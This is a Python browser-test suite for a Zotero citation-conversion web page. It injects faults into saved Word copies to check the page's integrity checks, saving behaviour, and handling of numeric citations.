#!/usr/bin/env python3
"""zoterify.html in a real browser: the copy it saves, and what else it gives
out and takes back. The page itself is tried in test-ui.py.

Seventeen parts, each in a page and a browser storage of its own, several at a
time (driver.py): all of them, or those named.

    check      the page's own check of a copy, given copies with a fault put
               into them: each is found, and said for what it is
    held       a copy that does not pass: not saved, and given when asked for
    saved      the tab Saved, and a copy that is no longer what one would get
    place      Save the document as…: written there, and never over the document
    numbers    raised numbers and numbers in round brackets, found, written and
               chosen by hand
    apart      citations in text boxes and headers, which are told of
    told       what a citation tells Zotero, whole in the copy; and documents
               as other programs and settings write them
    looked     the links looked over, sorted, and marked together
    again      Undo and Redo, several at once, and the keys that work everywhere
    kept       what the browser keeps: seen, forgotten and put back; refused;
               another window; leaving with what is kept nowhere
    storage    a storage that gives no answer, is full, or is left in the
               middle of a write
    decisions  a file of decisions, taken in before an analysis and after it
    prefer     a work that is in two libraries
    given      the workbook and the report
    paper      the tab in view, and the report, by the browser's print command;
               the report in a narrow window
    parts      nothing asked of anybody else, and a page that lacks a part
    later      what is asked for when it is wanted, and does not come

Run it as test-ui.py is run (its docstring says how):

    python3 zoterify/tests/test-copy.py
    python3 zoterify/tests/test-copy.py check held

Exit status is 0 when every check passes.
"""
import asyncio
import base64
import csv
import importlib.util
import io
import json
import os
import re
import shutil
import sqlite3
import sys
import tempfile
import warnings
import zipfile
from xml.dom import minidom

from asking import (CARDS, COUNTS, DONE, HERE, KEEPS_WAYS, KEPT, LINKS, NONE_KEPT, ON, READY, SAFARI, SLOW, STANDS, STATUS, TAB, UNDO, act, analyse, analyse_again, card, choose_option, fixture,
                    named, open_fixture, opening, save, seen, set_names, tab, take, tick, unfold)
from docx_read import W, comment_texts, make_docx, opened, paragraphs, part, visible_text, zotero_fields
from driver import CTRL, META, SHIFT, URL, run_parts

SAVED = '#zfSaved '
HEAD = "document.querySelector('.zf-saved-head').textContent"
SMITH = 'Smith J, 2020. Buffer erosion in dilute groundwater. Applied Clay Science 185, 105–117.'
JONES = 'Jones A, 2020. Copper corrosion under reducing conditions. Corrosion Science 3, 1–9.'
BROWN = 'Brown P, 2019. Groundwater flow at Forsmark. SKB R-19-01.'


# ---------------------------------------------------------------------------
# The check of a copy
# ---------------------------------------------------------------------------
# What the page gave its check at the last save, kept for the copies with a
# fault in them to be checked with; and one of them made and checked. `how`
# is a function of the text of a part, or null for a part to be taken out.
KEEP_JOB = "void (window.ZFCheck = ((own) => ({ own, check: (job, zip) => { window.__job = job; return own.check(job, zip); } }))(window.ZFCheck))"


def with_fault(name, how, job=''):
    return f"""(async () => {{
      const zip = await JSZip.loadAsync(__job.saved);
      const how = {how};
      const was = zip.file({json.dumps(name)}) ? await zip.file({json.dumps(name)}).async('string') : '';
      const now = how && how(was);
      if (how && now === was) return 'the fault was not put in';
      if (now === null) zip.remove({json.dumps(name)}); else zip.file({json.dumps(name)}, now, {{ createFolders: false }});
      const saved = await zip.generateAsync({{ type: 'uint8array', compression: 'DEFLATE' }});
      return (await ZFCheck.own.check(Object.assign({{}}, __job, {{ saved }}, {{ {job} }}), JSZip)).faults;
    }})()"""


def during(part, step, act, work):
    """Something done while the page is at work: `act` when it comes to a step of `work`, a function of one of its parts."""
    return f"""(async () => {{
      const own = {part};
      let done = false;
      window.{part} = Object.assign(Object.create(own), {{ {step}: (...given) => {{ if (!done) {{ done = true; {act}; }} return own.{step}(...given); }} }});
      try {{ await {work}; }} finally {{ window.{part} = own; }}
      return done;
    }})()"""


def changed(data, name, how):
    """A document with one of its parts changed; `how` is given the part's bytes."""
    out = io.BytesIO()
    with zipfile.ZipFile(io.BytesIO(data)) as was, zipfile.ZipFile(out, 'w', zipfile.ZIP_DEFLATED) as now:
        for i in was.infolist():
            now.writestr(i, how(was.read(i)) if i.filename == name else was.read(i))
    return out.getvalue()


def with_twice(data, name):
    """A document that has one of its parts a second time."""
    out = io.BytesIO(data)
    with warnings.catch_warnings(), zipfile.ZipFile(out, 'a') as z:
        warnings.simplefilter('ignore')
        z.writestr(name, z.read(name))
    return out.getvalue()


# Of the words of a fault what depends on nothing here.
REJECTED = 'with the changes rejected it is not the original again'
READS = 'it does not read as the original does'
DOC, NOTES, COMMENTS = 'word/document.xml', 'word/footnotes.xml', 'word/comments.xml'
FAULTS = [
    ('a part gone', 'word/styles.xml', 'null', ['the part word/styles.xml is gone']),
    ('a part changed by one letter', 'word/styles.xml', "(s) => s.replace('0563C1', '0563C2')", ['the part word/styles.xml has changed']),
    ('a part that was not there', 'word/extra.bin', "() => 'x'", ['it has a part it did not have, word/extra.bin']),
    ('a word changed', DOC, "(s) => s.replace('Nobody has', 'Nobody had')", [READS, REJECTED]),
    ('a space lost', DOC, "(s) => s.replace(' in a library', 'in a library')", [READS, REJECTED]),
    ('a word taken into bold', DOC, "(s) => s.replace('<w:r><w:t xml:space=\"preserve\">Case studies', '<w:r><w:rPr><w:b/></w:rPr><w:t xml:space=\"preserve\">Case studies')", [REJECTED]),
    ('a heading that is one no longer', DOC, "(s) => s.replace('<w:pStyle w:val=\"Heading1\"/>', '')", [REJECTED]),
    ('the language of a run lost', DOC, "(s) => s.replace('<w:rFonts w:ascii=\"Arial\" w:hAnsi=\"Arial\"/><w:lang w:val=\"en-GB\"/>', '<w:rFonts w:ascii=\"Arial\" w:hAnsi=\"Arial\"/>')", [REJECTED]),
    ("another's insertion accepted", DOC, "(s) => { const at = s.indexOf('<w:ins w:id=\"41\"'); const end = s.indexOf('>', at) + 1; const to = s.indexOf('</w:ins>', s.indexOf('</w:del>', at)); return s.slice(0, at) + s.slice(end, to) + s.slice(to + 8); }", [REJECTED]),
    ("another's deletion under another name", DOC, "(s) => s.replace('<w:del w:id=\"42\" w:author=\"Alice\"', '<w:del w:id=\"42\" w:author=\"Mallory\"')", [REJECTED]),
    ('a link that leads elsewhere', DOC, "(s) => s.replace('r:id=\"rId20\"', 'r:id=\"rId2\"')", [REJECTED]),
    ('a comment of somebody else off its place', DOC, "(s) => s.replace('<w:commentRangeStart w:id=\"3\"/>', '')", [REJECTED]),
    ('a table made wider', DOC, "(s) => s.replace('<w:gridCol w:w=\"4000\"/>', '<w:gridCol w:w=\"5000\"/>')", ['what stands around the paragraphs of word/document.xml is not what it was']),
    ('the page turned on its side', DOC, "(s) => s.replace('w:h=\"16838\"', 'w:h=\"11906\"')", ['what stands around the paragraphs of word/document.xml is not what it was']),
    ('a paragraph lost', DOC, "(s) => s.replace(/<w:p><w:r><w:t[^>]*>Uncited U.*?<\\/w:p>/u, '')", ['it has not as many paragraphs as the original', 'what stands around the paragraphs of word/document.xml is not what it was']),
    ('a word changed in a note', NOTES, "(s) => s.replace(' as well.', ' as ill.')", [READS, REJECTED]),
    ('a citation of another work', DOC, "(s) => s.replace('items/SMITH020', 'items/GARCI021')", ['a citation does not cite the items it was meant to']),
    ('a citation that shows other words', DOC, "(s) => s.replace('<w:t xml:space=\"preserve\">(2020, p. 4)</w:t>', '<w:t xml:space=\"preserve\">(2020, p. 5)</w:t>')", [READS, 'a citation does not show the text it is to show']),
    ('a citation of another page', DOC, "(s) => s.replace('\"locator\":\"4\"', '\"locator\":\"5\"')", ['a citation does not say where in a work, or the words, that stand in it']),
    ('one without the words before it', DOC, "(s) => s.replace(',\"prefix\":\"see\"', '')", ['a citation does not say where in a work, or the words, that stand in it']),
    ('one that does not know its words', DOC, "(s) => s.replace('\"plainCitation\":\"(2020, p. 4)\"', '\"plainCitation\":\"(2020, p. 5)\"')", ['a citation does not know the text it shows']),
    ('one that cannot be read', DOC, "(s) => s.replace('{\"citationID\":\"', '{\"citationID\":')", ['a citation in it cannot be read']),
    ('one that is none', DOC, "(s) => s.replace('ADDIN ZOTERO_ITEM CSL_CITATION {\"citationID\":\"', 'ADDIN SOMETHING CSL_CITATION {\"citationID\":\"')", ['it has 16 new citations, not 17']),
    ('the one from before gone', DOC, "(s) => s.replace('\"citationID\":\"old1\"', '\"citationID\":\"old2\"')", [REJECTED, 'a Zotero citation that was there before is gone', 'it has 18 new citations, not 17']),
    ('two changes with one id', DOC, "(s) => { const ids = [...s.matchAll(/<w:(?:ins|del) w:id=\"(\\d+)\" w:author=\"Zoterify\"/gu)].map((m) => m[1]); return s.replace(`w:id=\"${ids[1]}\"`, `w:id=\"${ids[0]}\"`); }", ['two changes have one id']),
    ('a comment that has no end', DOC, "(s) => s.replace(/<w:commentRangeEnd w:id=\"(?!3\")\\d+\"\\/>/u, '')", ['a comment has lost its text or its place']),
    ('a comment without its text', COMMENTS, "(s) => s.replace(/<w:comment (?:(?!<w:comment ).)*Zzyzx 1999(?:(?!<\\/w:comment>).)*<\\/w:comment>/u, '')", ['a comment has lost its text or its place']),
    ("somebody else's comment gone", COMMENTS, "(s) => s.replace(/<w:comment w:id=\"3\".*?<\\/w:comment>/u, '')", ['something that was in word/comments.xml is gone']),
    ('a setting lost', 'word/settings.xml', "(s) => s.replace('<w:defaultTabStop w:val=\"720\"/>', '')", ['something that was in word/settings.xml is gone']),
    ('a part no longer said to be what it is', '[Content_Types].xml', "(s) => s.replace(/<Override PartName=\"\\/word\\/footnotes.xml\"[^>]*>/u, '')", ['something that was in [Content_Types].xml is gone']),
]


async def part_check(p):
    await p.ev(KEEP_JOB)
    await open_fixture(p)
    await analyse(p)
    await p.press(f"({card('Nilsson 2015')}.querySelectorAll('[data-on-click=\"zf:choose\"]')[1])")
    await save(p)
    p.check('a good copy has no fault, packed anew either', await p.ev(with_fault('word/styles.xml', "(s) => s", "").replace("if (how && now === was) return 'the fault was not put in';", '')), [])
    for what, name, how, want in FAULTS:
        got = await p.ev(with_fault(name, how))
        p.check(f'{what}: found', sorted(got) if isinstance(got, list) else got, sorted(want))
    gone = await p.ev(with_fault(DOC, "(s) => s.slice(0, -40)"))
    p.check('a document that is no longer well formed cannot be opened again', [len(gone), gone[0].startswith('it cannot be opened again (')], [1, True])
    cut = await p.ev("ZFCheck.own.check(Object.assign({}, __job, { saved: __job.saved.slice(0, 5000) }), JSZip).then((r) => r.faults)")
    p.check('... nor one that is cut short', [len(cut), cut[0].startswith('it cannot be opened again (')], [1, True])
    twice = base64.b64encode(with_twice((await p.saved())[1], 'word/styles.xml')).decode()
    p.check('a part that is in it twice is found', await p.ev(f"ZFCheck.own.check({{ ...__job, saved: Uint8Array.from(atob('{twice}'), (c) => c.charCodeAt(0)) }}, JSZip).then((r) => r.faults)"), ['a part is in it twice'])
    p.check('a citation meant for another place is found', await p.ev(
        "(() => { const r = __job.result; const written = r.written.map((w, k) => (k ? w : { ...w, group: { ...w.group, para: w.group.para + 1, start: 0 } })); return ZFCheck.own.check({ ...__job, result: { ...r, written } }, JSZip).then((x) => x.faults.includes('a citation is in another paragraph than was meant')); })()"))
    p.check('... and a comment that is wanting', await p.ev("ZFCheck.own.check({ ...__job, result: { ...__job.result, summarised: false } }, JSZip).then((r) => r.faults)"), ['a comment is missing'])

    # Without tracked changes the paragraphs with a citation cannot be taken back; the others are held to what they were.
    await tick(p, False, 'zfTrack', 'zfComment', 'zfSummaryComment')
    await save(p)
    p.check('a copy without tracked changes: good', await p.ev('ZFPage.getState().saved.faults'), [])
    p.check('... a paragraph changed that no citation is in', await p.ev(with_fault(DOC, "(s) => s.replace('<w:r><w:t xml:space=\"preserve\">Case studies', '<w:r><w:rPr><w:b/></w:rPr><w:t xml:space=\"preserve\">Case studies')")), ['a paragraph without a citation has changed'])
    p.check('... or a word of one there is', await p.ev(with_fault(DOC, "(s) => s.replace('in most holes', 'in some holes')")), [READS])

    # Track Changes was on, and is to be off in the copy: that is no fault of it.
    await p.give(('on.docx', changed(fixture('fixture.docx'), 'word/settings.xml', lambda xml: xml.replace(b'<w:defaultTabStop', b'<w:trackRevisions/><w:defaultTabStop'))))
    await p.need(READY, 'the document')
    await analyse(p)
    await tick(p, False, 'zfKeepTracking')
    _, data = await save(p)
    p.check('Track Changes put off in the copy is no fault', [await p.ev('ZFPage.getState().saved.faults'), b'trackRevisions' in opened(data).read('word/settings.xml')], [[], False])


async def emptied(p):
    """What is left of a file nothing was written to: nothing. (A browser in which a handle cannot remove its file has no dialog for a place either.)"""
    return None if await p.ev("'remove' in FileSystemHandle.prototype") else ''


async def part_held(p):
    own = "window.ZFCheck = ((own) => ({ own, check: %s }))(window.ZFCheck.own || window.ZFCheck)"
    await open_fixture(p)
    await analyse(p)
    await p.ev('void (' + own % "async () => ({ faults: ['the part word/<b>x</b>.png has changed', 'two changes have one id'], facts: null })" + ')')
    await p.press('#zfSave')
    await p.need('ZFPage.getState().saved && !ZFPage.getState().busy', 'the save')
    p.check('a copy that does not pass its check is not saved, and that is said', await p.ev(f"[__saved.length, {STATUS}, document.getElementById('zfStatus').classList.contains('error'), {TAB}]"),
            [0, 'The copy did not pass its check, and was not saved. The tab Saved says what is wrong with it.', True, 'saved'])
    p.check('... the tab with the number of them', (await p.ev(COUNTS))['saved'], '2')
    p.check('... with what is wrong with it, and what may be done', await p.ev("[document.querySelector('.zf-saved-head h2').textContent, document.querySelectorAll('.zf-saved-head p')[0].textContent, [...document.querySelectorAll('#zfSaved h3')].map((e) => e.firstChild.textContent)]"),
            ['The copy was not saved', 'It was read again before it was to be saved, and is not as it should be: the part word/<b>x</b>.png has changed; two changes have one id.', ['What stayed text']])
    page = "document.getElementById('zfReportView').contentDocument"
    titles = f"[...{page}.querySelectorAll('h2')].map((h) => h.firstChild.textContent)"
    await take(p, 'Report…')
    await p.need(f"document.getElementById('zfReport').open && {page}.querySelector('footer')", 'the report')
    p.check('... of a copy that is held back the report says nothing', (await p.ev(titles))[0], 'Open')
    await p.press(act('reportClose'))
    await p.press(act('saveAnyway', SAVED))
    await p.says('it is given when it is asked for all the same', "[__saved.length, __saved[0].name]", [1, 'fixture_zotero.docx'])
    p.check('... and still said not to have passed', await p.ev(f"[{HEAD}.includes('It did not pass its check: the part word/<b>x</b>.png has changed; two changes have one id. Look it over in Word before you use it.'), document.querySelectorAll('.zf-checked').length]"), [True, 0])
    await take(p, 'Report…')
    p.check('... in the report as well', await p.ev("document.getElementById('zfReportView').srcdoc.includes('It did not pass its check: the part word/&lt;b&gt;x&lt;/b&gt;.png has changed; two changes have one id.')"))
    await p.press(act('reportClose'))

    await p.ev("__picks.save = 'held.docx'")
    await take(p, 'Save the document as…')
    await p.need(f"{STATUS}.startsWith('The copy did not pass')", 'the save')
    await p.says('to a place chosen for it nothing is written, and no empty file is left there', "__disk.read('held.docx')", await emptied(p))
    await p.press(act('saveAnyway', SAVED))
    await p.says('... and asked for all the same it is a download, the place given up', "[__saved.length, __saved.at(-1).name]", [2, 'held.docx'])

    await p.ev('void (' + own % "() => { throw new Error('a fault of the test\\'s own'); }" + ')')
    await p.press('#zfSave')
    await p.says('a check that cannot be made holds the copy back too', "document.querySelectorAll('.zf-saved-head p')[0].textContent",
                 "It was read again before it was to be saved, and is not as it should be: it could not be checked (a fault of the test's own).")
    p.check('... which the console is told', await p.told("a fault of the test's own"), 1)
    await p.ev('void (window.ZFCheck = window.ZFCheck.own)')
    await save(p)
    p.check('with the page\'s own check it is saved', await p.ev("document.querySelector('.zf-saved-head h2').textContent"), 'Saved fixture_zotero.docx')


# ---------------------------------------------------------------------------
# The tab Saved
# ---------------------------------------------------------------------------
STALE = "(document.querySelector('.zf-stale') || document.createElement('i')).textContent"


async def part_saved(p):
    await open_fixture(p)
    await analyse(p)
    name, first = await save(p)
    p.check('a save leads to the tab Saved', await p.ev(f"[{TAB}, document.getElementById('zfTab-saved').hidden]"), ['saved', False])
    p.check('its head: what was done, and that the document itself is as it was', await p.ev("[...document.querySelectorAll('.zf-saved-head p')].map((e) => e.textContent)"), [
        '16 of the 21 citations in the text are Zotero’s in this copy, each a tracked change by “Zoterify”. Track Changes is on in it. Your own document is as it was.',
        'A comment at the start of the copy says what was done and what was not.'])
    p.check('what is to be done in Word now, by what was saved and what the document has', await p.ev("[...document.querySelectorAll('.zf-now > li')].map((e) => e.textContent)"), [
        'Open fixture_zotero.docx and look the changes over: the typed citation is struck through, and the one from Zotero stands beside it.',
        'Accept the changes: Review → Accept → Accept All Changes. There are changes by others in it too: to accept these alone, show only those by “Zoterify” first (Review → Show Markup → Specific People), and choose Accept All Changes Shown. Zotero wants its citations not to be tracked changes.',
        'Press Refresh in Zotero’s tab. The first time, Zotero asks for a citation style; then it formats every citation in it.',
        'The reference list is still the typed one. Put the cursor where Zotero’s is to stand, press Add/Edit Bibliography, and delete the typed one. Zotero’s has the works that are cited: 1 entry of yours that nothing cites is not in it, unless you add it there.'])
    p.check('what stayed text, and why', await p.ev("[...document.querySelectorAll('.zf-left li')].map((e) => e.textContent)"), [
        '(Smith, 2020) ¶ 9 the text contains a footnote reference', '(Zzyzx, 1999) ¶ 12 not found in the Zotero library', '(Smith, 2020; Zzyzx, 1999) ¶ 13 Zzyzx 1999: not found in the Zotero library',
        '(Stone et al., 2017) ¶ 17 an item from another year fits, but it was not confirmed', '(Nilsson, 2015) ¶ 18 several items fit, and none was chosen'])
    facts = await p.ev("[...document.querySelectorAll('.zf-checked li')].map((e) => e.textContent)")
    p.check('what was checked, in numbers', facts, [
        'With the changes rejected it is your document again, and with them accepted it reads as before: 31 paragraphs compared, with their formatting, tables and notes.',
        '16 new citations: each has its text, and the items it is to cite.', '3 other parts of the file, such as pictures, styles and headers, are the same to the last byte.', '6 comments: each has its place.'])
    await p.press("(document.querySelectorAll('.zf-left .zf-link')[1])")
    await p.says('a place leads to it in the text', f"[{TAB}, document.querySelector('.zf-here .zf-cite').textContent]", ['doc', 'Zzyzx 1999'])
    await tab(p, 'saved')
    await p.press(act('downloadAgain', SAVED))
    await p.need('__saved.length === 2', 'the copy, once more')
    p.check('Download it again gives the same file', await p.saved(), (name, first))
    p.check('... and nothing of it is out of date', await p.ev(STALE), '')

    # --- what is decided while it is written is not in it ---------------------------
    await tab(p, 'review')
    await p.ev(during('ZFDocx', 'writeCitations', f"{card('Stone et al. 2017', act('choose'))}.click(); {card('Zzyzx 1999', act('notCitation'))}.click()", 'ZFPage.save()'))
    left = "[...document.querySelectorAll('.zf-left li')].map((e) => [e.textContent, e.querySelectorAll('button').length])"
    p.check('decided while it is written: the copy is said to be without it, and what stayed text in it for what reason', [await p.ev(STALE), (await p.ev(left))[1:4]], [
        'You have changed something since, and that is not in the copy. Save again',
        [['(Zzyzx, 1999) ¶ 12 not found in the Zotero library', 0], ['(Smith, 2020; Zzyzx, 1999) ¶ 13 Zzyzx 1999: not found in the Zotero library', 1], ['(Stone et al., 2017) ¶ 17 an item from another year fits, but it was not confirmed', 1]]])
    said = [line for lines in comment_texts(opened((await p.saved())[1]).read('word/comments.xml'), 'Zoterify').values() for line in lines]
    p.check('... as its comments say', [line for line in said if line.startswith(('Zzyzx', 'Stone'))], ['Zzyzx 1999: not found in the Zotero library.'] * 2 + ['Stone et al. 2017: an item from another year fits, but it was not confirmed.'])
    p.check('... which count the citations there were then, as the tab does', [[line for line in said if line.startswith('Found')], await p.ev("document.querySelector('.zf-saved-head p').textContent.split(' in the text')[0]")],
            [['Found: 24 references in 21 in-text citations.'], '16 of the 21 citations'])
    await p.key('z', 'z', mods=META)
    await p.says('... and taken back it is what one would get', STALE, '')

    # --- no longer what one would get -------------------------------------------
    await tab(p, 'review')
    await p.press(card('Stone et al. 2017', act('choose')))
    await tab(p, 'saved')
    p.check('after another decision it says that it is not in the copy', await p.ev(STALE), 'You have changed something since, and that is not in the copy. Save again')
    await p.ev("document.getElementById('zfTab-review').click()")
    await p.press(seen('undo'))
    await tab(p, 'saved')
    p.check('... taken back, it is right again', await p.ev(STALE), '')
    await tick(p, False, 'zfSummaryComment')
    await tab(p, 'review')
    await tab(p, 'saved')
    p.check('a setting of the writing counts as well', await p.ev(STALE), 'You have changed something since, and that is not in the copy. Save again')
    _, again = await save(p, by=lambda: p.press(SAVED + act('save', '.zf-stale ')))
    p.check('... and Save again saves it so', [await p.ev(STALE), len(comment_texts(opened(again).read('word/comments.xml'), 'Zoterify'))], ['', 5])
    await tick(p, True, 'zfSummaryComment')
    await p.need(f"{STALE} !== ''", 'the line about it')
    await unfold(p, 'zfAuthor')
    await p.press('#zfAuthor', count=3)
    await p.type('Somebody')
    _, again = await save(p, by=lambda: p.press(SAVED + act('save', '.zf-stale ')))
    p.check('... also pressed straight from a box that was typed in', len(comment_texts(opened(again).read('word/comments.xml'), 'Somebody')), 6)
    await choose_option(p, 'zfLevel', '2')
    await tab(p, 'review')
    await tab(p, 'saved')
    p.check('a setting of the analysis asks for another one', await p.ev(STALE), 'You changed the setting after the analysis, and that is not in the copy. Analyse again')
    await p.press(SAVED + act('analyse', '.zf-stale '))
    await p.says('... after which there is no copy yet, and To review is shown', f"[{TAB}, document.getElementById('zfTab-saved').hidden, !!ZFPage.getState().saved]", ['review', True, False])

    # --- without tracked changes, and nothing left as text -------------------------
    await p.give(('one.docm', make_docx(['Erosion was measured (Smith 2020).'])))
    await analyse(p)
    await tick(p, False, 'zfTrack', 'zfKeepTracking')
    n, data = await save(p)
    p.check('a document with macros is saved as one', [n, await p.ev('__saved.at(-1).blob.type')], ['one_zotero.docm', 'application/vnd.ms-word.document.macroenabled.12'])
    p.check('one citation, one step to accept less, and no list to replace', await p.ev(f"[{STATUS}, document.querySelector('.zf-saved-head p').textContent, [...document.querySelectorAll('.zf-now > li')].map((e) => e.textContent), document.querySelectorAll('.zf-left').length]"), [
        'Saved one_zotero.docm. The one citation in the text is now Zotero’s.', 'The one citation in the text is Zotero’s in this copy. Track Changes is off in it. Your own document is as it was.',
        ['Open one_zotero.docm.', 'Press Refresh in Zotero’s tab. The first time, Zotero asks for a citation style; then it formats every citation in it.'], 0])

    # --- each reason there is for leaving a place as text ------------------------------
    texts = ['Erosion was measured (Smith 2020), and something else (Zzyzx 1999, p. 3; Zzyzx 1999, p. 9).', 'Water flows (Brown 2019), as was seen (Smith 2020, updated in 2021).',
             'Nothing is known (Zzyzx 1999; Yttre 2012).', 'References', 'Smith J, 2020. Buffer erosion of clay. Applied Clay Science 185, 105–117.', 'Brown P, 2019. Something else altogether. A Journal 3, 1–2.']
    await p.give(('why.docx', make_docx(texts, headings=(3,))))
    await analyse(p)
    await p.press(card('Yttre 2012', act('leave')))
    await tab(p, 'linked')
    p.check('a link with only a part of the title in the list says so', await p.ev("[...document.querySelectorAll('#zfLinked tbody tr')].map((r) => [r.querySelector('b').textContent, r.querySelector('.zf-status-tag').textContent])"),
            [['Smith 2020', 'name and year; the title in the list differs']])
    _, data = await save(p)
    p.check('why each place stayed text, a reference that stands in it twice named once', await p.ev("[...document.querySelectorAll('.zf-left li')].map((e) => e.textContent)"), [
        '(Zzyzx 1999, p. 3; Zzyzx 1999, p. 9) ¶ 1 Zzyzx 1999: not found in the Zotero library', '(Brown 2019) ¶ 2 only loose matches were found, and none was chosen', '(Smith 2020, updated in 2021) ¶ 2 a year in it has no author',
        '(Zzyzx 1999; Yttre 2012) ¶ 3 Zzyzx 1999: not found in the Zotero library; Yttre 2012: left as text on purpose'])
    said = sorted(lines for lines in comment_texts(opened(data).read('word/comments.xml'), 'Somebody').values() if len(lines) < 4)
    as_text = 'Zoterify read this as an in-text citation but left it as text'
    p.check('... in the comments too, with what the analysis noted of it', said, [
        [f'{as_text}.', 'Brown 2019: only loose matches were found, and none was chosen. The authors and the year fit an item, but the title in the reference list is another.'],
        [f'{as_text}.', 'Zzyzx 1999: not found in the Zotero library.'], [f'{as_text}.', 'Zzyzx 1999: not found in the Zotero library.', 'Yttre 2012: left as text on purpose.'], [f'{as_text}: a year in it has no author.']])
    await p.press("(document.querySelector('.zf-left .zf-link'))")
    await p.says('the place of the second citation in a paragraph leads to that one', "document.querySelector('.zf-here .zf-cite').textContent", 'Zzyzx 1999')
    await tab(p, 'saved')
    await p.give(('two.docx', make_docx(['Another (Smith 2020).'])))
    p.check('with another document opened, the tab goes', await p.ev(f"[{TAB}, document.getElementById('zfTab-saved').hidden]"), ['review', True])


# ---------------------------------------------------------------------------
# A place chosen for the copy
# ---------------------------------------------------------------------------

async def part_place(p):
    await open_fixture(p)
    await analyse(p)
    said = await p.ev(STATUS)
    await take(p, 'Save the document as…')
    await p.need("__picks.asked.length === 1", 'the dialog')
    p.check('its dialog closed, nothing is done, and nothing said', await p.ev(f"[__picks.asked, ZFPage.getState().saved, __saved.length, {STATUS}]"), [[['save', 'zoterify-copy']], None, 0, said])
    await p.ev("__picks.save = 'out/My copy.docx'")
    await take(p, 'Save the document as…')
    await p.need('ZFPage.getState().saved && !ZFPage.getState().busy', 'the save')
    p.check('the copy goes to the place chosen, under the name given there, and is no download', await p.ev(f"[__picks.suggested, {STATUS}, __saved.length, document.querySelector('.zf-saved-head h2').textContent, !!document.querySelector('#zfSaved [data-on-click=\"zf:downloadAgain\"]')]"),
            ['fixture_zotero.docx', 'Saved My copy.docx. 16 of the 21 citations in the text are now Zotero’s; 5 places left as text, each with a comment.', 0, 'Saved My copy.docx', False])
    there = base64.b64decode(await p.ev("__disk.read('out/My copy.docx')"))
    p.check('... whole', len([f for f in zotero_fields(part(opened(there))) if not f['deleted']]), 16)

    # --- never over the document itself -----------------------------------------------
    same = "ZFPage.getState().doc.name"
    await p.put('mine.docx', fixture('fixture.docx'))
    await p.ev("__picks.file = 'mine.docx'")
    await p.press('#zfDocOpen')
    await p.need(f"{same} === 'mine.docx' && {READY}", 'the document by its dialog')
    if not await p.ev(KEEPS_WAYS):
        await p.told('zoterify: the browser keeps nothing')
    await analyse(p)
    await p.ev("__picks.save = 'mine.docx'")
    await take(p, 'Save the document as…')
    await p.says('the document itself is no place for the copy', STATUS, 'mine.docx is the document itself, which this page never changes. Choose another name for the copy.')
    p.check('... it is as it was', base64.b64decode(await p.ev("__disk.read('mine.docx')")), fixture('fixture.docx'))
    await p.put('same.docx', fixture('fixture.docx'))
    await p.ev("__picks.save = 'same.docx'")
    await take(p, 'Save the document as…')
    await p.says('nor is a file with the same in it, where the browser cannot tell which it is', STATUS, 'same.docx is the document itself, which this page never changes. Choose another name for the copy.')
    later = make_docx(['Written in Word since (Smith 2020).'])
    await p.put('mine.docx', later)
    await p.ev("__picks.save = 'mine.docx'")
    await take(p, 'Save the document as…')
    await p.says('... and the document itself is none when it has been changed since it was read', STATUS, 'mine.docx is the document itself, which this page never changes. Choose another name for the copy.')
    p.check('... it is as it was changed', base64.b64decode(await p.ev("__disk.read('mine.docx')")), later)
    await p.put('old copy.docx', make_docx(['An older one.']))
    await p.ev("__picks.save = 'old copy.docx'")
    await take(p, 'Save the document as…')
    await p.need(f"{STATUS}.startsWith('Saved old copy.docx.')", 'the save')
    p.check('another file may be written over: the dialog has asked', len(paragraphs(part(opened(base64.b64decode(await p.ev("__disk.read('old copy.docx')")))))), 30)

    # --- a place that cannot be written to ------------------------------------------------
    await p.ev("void (window.__write = FileSystemFileHandle.prototype.createWritable, FileSystemFileHandle.prototype.createWritable = async () => { throw new DOMException('The disk is full', 'QuotaExceededError'); })")
    await p.ev("__picks.save = 'full.docx'")
    await take(p, 'Save the document as…')
    await p.says('a place that cannot be written to is said to be so', STATUS, 'Saving failed: The disk is full.')
    p.check('... and no empty file is left there', await p.ev("__disk.read('full.docx')"), await emptied(p))
    p.check('... which the console is told', await p.told('The disk is full'), 1)
    await tick(p, False, 'zfSummaryComment')
    await p.says('... and the tab Saved is still of the copy before it, which is there', "document.querySelector('.zf-saved-head h2').textContent", 'Saved old copy.docx')
    await tick(p, True, 'zfSummaryComment')
    await p.ev('void (FileSystemFileHandle.prototype.createWritable = window.__write)')
    await tick(p, False, 'zfComment', 'zfSummaryComment')
    await open_fixture(p, 'none.docx', make_docx(['It was drawn (Zzyzx 1999).']))
    await analyse(p)
    await p.ev("__picks.save = 'nothing.docx'")
    await take(p, 'Save the document as…')
    await p.says('with nothing to write no copy is made', STATUS, 'Nothing is resolved yet, so there is nothing to write.')
    p.check('... nor an empty file in the place chosen for it', await p.ev("__disk.read('nothing.docx')"), await emptied(p))
    await tick(p, True, 'zfComment', 'zfSummaryComment')
    await p.ev('delete window.showSaveFilePicker')
    await p.press('#zfExport')
    await p.says('a browser without the dialog has no such row', "document.activeElement.querySelector('b').textContent", 'Report…')
    await p.key('Escape')


# ---------------------------------------------------------------------------
# Numbers that cite
# ---------------------------------------------------------------------------
LIST = ['References', SMITH, JONES, BROWN]
FOUND = "(document.getElementById('zfNumbersFound').hidden ? '' : document.getElementById('zfNumbersFound').textContent)"


async def part_numbers(p):
    raised = [['Erosion was measured', ('1', 'raised'), ', and transport', ('2,3', 'raised'), ' in rock.'], ['An area of 5 m', ('2', 'raised'), ' was seen', ('3', 'raised'), '.'], *LIST]
    await open_fixture(p, 'raised.docx', make_docx(raised, headings=(2,), numbered=(3, 4, 5)))
    await analyse(p)
    p.check('raised numbers cite the entries of the list', await p.ev(LINKS), {'[1]': 'SMITH020', '[2]': 'JONES20B', '[3]': 'BROWN019'})
    p.check('... which way it is, is said under the setting', await p.ev(FOUND), 'This document cites with raised numbers: 4 references.')
    p.check('... but not of a unit, which is nothing to ask about', await p.ev("[ZFPage.getState().run.works.get([...ZFPage.getState().run.works.keys()][1]).at.length, ZFPage.getState().run.aside.size]"), [1, 0])
    await tab(p, 'doc')
    p.check('they are raised in the text of the tab Document, those that cite and those that do not', await p.ev("[...document.querySelectorAll('.zf-p')].slice(0, 2).map((e) => [e.textContent, [...e.querySelectorAll('sup')].map((s) => s.textContent).join(''), [...e.querySelectorAll('.zf-m')].map((m) => m.textContent)])"),
            [['Erosion was measured1, and transport2,3 in rock.', '12,3', ['1', '2', '3']], ['An area of 5 m2 was seen3.', '23', ['3']]])
    _, data = await save(p)
    p.check('... and in the tab Saved the copy passed its check', await p.ev('ZFPage.getState().saved.faults'), [])
    doc = part(opened(data))
